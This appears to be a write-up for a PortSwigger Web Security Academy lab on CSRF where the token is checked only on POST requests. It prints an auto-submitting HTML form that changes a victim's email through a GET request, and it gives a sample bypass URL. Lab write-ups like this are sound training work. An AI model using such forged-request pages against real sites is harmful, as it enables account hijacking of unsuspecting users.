---
title: "CSRF with Token Validation Based on HTTP Method | PortSwigger"
description: >-
  CSRF with Token Validation Based on HTTP Method notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: repeat
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# CSRF with Token Validation Based on HTTP Method

### CSRF Where Token Validation Depends on Request Method

{% embed URL="https://portswigger.net/web-security/CSRF/bypassing-token-validation/lab-token-validation-depends-on-request-method" %}

#### Lab Context

The email change feature is vulnerable to a CSRF attack. A defence is present, but it is only applied to certain types of requests. Purpose: Host a page on the exploit server that forces the victim to change his email address. /
Credentials provided for tests: `wiener:peter`.

#### Constat

* A CSRF token is checked for **POST** requests.

<figure><img src="../../.gitbook/assets/{7AC1E905-8E8F-4586-AD8A-5B5456F76E93}.png" alt=""><figcaption></figcaption></figure>

* The same action accepted in **GET** **n
* Point concerned: `/my-account/change-email`.

<figure><img src="../../.gitbook/assets/{209AEB89-40CF-4130-A44B-5C24F83AD2DE}.png" alt=""><figcaption></figcaption></figure>

Hosting on the server runs a page that automatically sends a **GET** query to the email changeendpoint:

```html
<form class="login-form" name="change-email-form" action="https://0a72007c0337ccb880ed1c9b00fa00d1.web-security-academy.net/my-account/change-email" method="GET">
           <input required="" type="email" name="email" value="Hacked@byjordan.com">
</form>

<script>
   document.forms[0].submit();
</script>
```

The following URL illustrates the bypass (no token required in GET)

```html
/my-account/change-email?email=test%40test.com
```

<figure><img src="../../.gitbook/assets/{C0479810-BBD1-4F65-B125-66A8FB36BD82}.png" alt=""><figcaption></figcaption></figure>
